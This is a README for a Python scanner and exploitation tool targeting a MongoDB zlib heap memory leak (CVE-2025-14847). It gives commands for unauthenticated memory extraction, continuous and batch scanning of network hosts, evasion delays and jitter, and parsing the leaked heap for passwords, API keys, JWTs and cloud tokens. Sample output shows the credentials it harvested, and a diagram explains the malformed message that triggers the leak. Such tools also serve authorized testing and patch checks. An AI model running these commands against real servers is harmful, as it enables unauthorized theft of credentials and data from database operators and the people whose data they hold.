# MongoBleed CLI Tool

Command-line scanner and exploitation tool for CVE-2025-14847 (MongoBleed).

## Installation

```bash
# No external dependencies required
cd cli

# Optional: create virtual environment
python -m venv venv
source venv/bin/activate  # or venv\Scripts\activate on Windows

# Run the tool
python mongobleed.py --help
```

## Usage

### Detection

```bash
# Check if target is vulnerable (default action)
python mongobleed.py -t localhost:27017

# Verbose output
python mongobleed.py -t localhost:27017 -v

# Get version information
python mongobleed.py -t localhost:27017 --version

# Safe mode - detection only, no exploitation
python mongobleed.py -t localhost:27017 -s
```

### Exploitation

```bash
# Extract memory (default 64KB)
python mongobleed.py -t localhost:27017 -e

# Extract specific amount
python mongobleed.py -t localhost:27017 -e --size 1048576  # 1MB

# Multiple extraction rounds
python mongobleed.py -t localhost:27017 -e --batch 10

# Continuous extraction
python mongobleed.py -t localhost:27017 --continuous
```

### Analysis

```bash
# Parse for credentials
python mongobleed.py -t localhost:27017 -e --credentials

# Parse for tokens
python mongobleed.py -t localhost:27017 -e --tokens

# Extract printable strings
python mongobleed.py -t localhost:27017 -e --strings

# Hexdump output
python mongobleed.py -t localhost:27017 -e --hexdump
```

### Batch Scanning

```bash
# Scan multiple targets
python mongobleed.py -T targets.txt

# With threading
python mongobleed.py -T targets.txt -j 20

# Save results to JSON
python mongobleed.py -T targets.txt -o results.json
```

## Options

```
Target:
  -t, --target        Target MongoDB host:port
  -T, --targets       File with target list

Detection:
  --detect            Detect if target is vulnerable (default action)
  --version           Show MongoDB version
  -s, --safe          Safe mode - detection only, no exploitation

Exploitation:
  -e, --extract       Extract memory via offset scanning
  --min-offset N      Minimum offset to probe (default: 20)
  --max-offset N      Maximum offset to probe (default: 8192)
  --continuous        Continuous extraction mode
  --force             Force extraction even if version check fails

Analysis:
  --credentials       Parse for credentials
  --tokens            Parse for tokens
  --strings           Extract printable strings
  --hexdump           Display hexdump

Evasion:
  --delay MS          Delay between requests
  --jitter            Random delay jitter

Output:
  -o, --output FILE   Output file (JSON)
  -v, --verbose       Verbose output
  -q, --quiet         Quiet mode
  --json              JSON output
  --no-color          Disable colors

Connection:
  --timeout SECS      Connection timeout (default: 10)
  -j, --threads N     Threads for batch scanning (default: 10)
```

## Examples

### Quick Vulnerability Check

```bash
$ python mongobleed.py -t localhost:27017

╔╦╗┌─┐┌┐┌┌─┐┌─┐╔╗ ┬  ┌─┐┌─┐┌┬┐
║║║│ │││││ ┬│ │╠╩╗│  ├┤ ├┤  ││
╩ ╩└─┘┘└┘└─┘└─┘╚═╝┴─┘└─┘└─┘─┴┘
CVE-2025-14847 Scanner & Exploit

[VULNERABLE] localhost:27017 - Version 4.4.29 is VULNERABLE (zlib enabled)
```

### Extract Memory via Offset Scanning

```bash
$ python mongobleed.py -t localhost:27017 -e --max-offset 4000

[*] Extracting memory via offset scanning...
[+] Offset 629: len=20: p time-of-death sets
[+] Offset 3305: len=194: ion: { name: "MongoDB Shell" }, driver: { name: "MongoDB Internal Client"...
[+] Offset 3615: len=3454: erlay overlay rw,lowerdir=/var/lib/containerd/io.containerd.snapshotter...
[+] Scan complete: 15 unique fragments, 3811 total bytes

[+] Extracted 1 fragments (3811 bytes)
```

### Parse Leaked Memory for Credentials

```bash
$ python mongobleed.py -t localhost:27017 -e --credentials

# When sensitive data is in heap memory, you may find:
[!] Found 3 potential credentials:
  password: SuperSecretAdminP@ssw0rd!2025
  api_key: mk_live_aB3xY9zK2mN5pQ8rS1tU4vW7
  mongodb_uri: mongodb://mongo_admin:M0ng0_Adm1n_S3cr3t!@...
```

**Note:** Heap memory leaks are probabilistic - the exact data depends on what's in memory at the time. Run multiple scans for best results.

### Batch Scan Network

```bash
$ cat targets.txt
192.168.1.10:27017
192.168.1.11:27017
192.168.1.12:27017

$ python mongobleed.py -T targets.txt -j 20 -o results.json

[*] Scanning 3 targets with 20 threads...
[VULNERABLE] 192.168.1.10:27017 - Version 6.0.26 is VULNERABLE (zlib enabled)
[SAFE] 192.168.1.11:27017 - Version 8.0.17 is not in vulnerable range
[SAFE] 192.168.1.12:27017 - Version 8.0.16 - zlib compression not enabled

[*] Summary: 1/3 targets vulnerable
[+] Results saved to results.json
```

## Detection Patterns

The tool searches for the following credential patterns:

| Type | Pattern |
|------|---------|
| password | `password: value`, `passwd=value` |
| api_key | `api_key: sk_live_...`, `api-key=...` |
| jwt | `eyJ...` (Base64 JWT format) |
| mongodb_uri | `mongodb://user:pass@host` |
| stripe_key | `sk_live_...`, `pk_live_...` |
| openai_key | `sk-...` (48+ chars) |
| aws_access_key | `AKIA...` |
| github_token | `ghp_...` |
| slack_token | `xoxb-...`, `xoxp-...` |
| ctf_flag | `FLAG{...}` |

## How It Works

MongoBleed exploits CVE-2025-14847, a memory leak vulnerability in MongoDB's zlib message decompression:

1. **Connect** to MongoDB (no authentication required)
2. **Send** malformed OP_COMPRESSED message with inflated `uncompressedSize`
3. **Trigger** buffer over-allocation in MongoDB server
4. **Receive** error response containing uninitialized heap memory
5. **Parse** extracted memory for sensitive data

```
┌─────────────────────────────────────────┐
│ OP_COMPRESSED Message                    │
├─────────────────────────────────────────┤
│ originalOpcode: OP_MSG (2013)           │
│ uncompressedSize: 1MB (INFLATED!)       │  ← Bug trigger
│ compressorId: zlib (2)                  │
│ compressedMessage: [1KB actual data]    │
└─────────────────────────────────────────┘
                    ↓
┌─────────────────────────────────────────┐
│ Server allocates 1MB buffer             │
│ [1KB real] [999KB heap garbage]         │
└─────────────────────────────────────────┘
                    ↓
┌─────────────────────────────────────────┐
│ Error response leaks heap contents      │
│ "invalid BSON: password=secret123..."   │
└─────────────────────────────────────────┘
```

## Limitations

- Requires zlib compression to be enabled on the target
- Memory contents are random - multiple extractions may be needed
- Some data may be fragmented or partial
- Rate limiting may affect continuous extraction
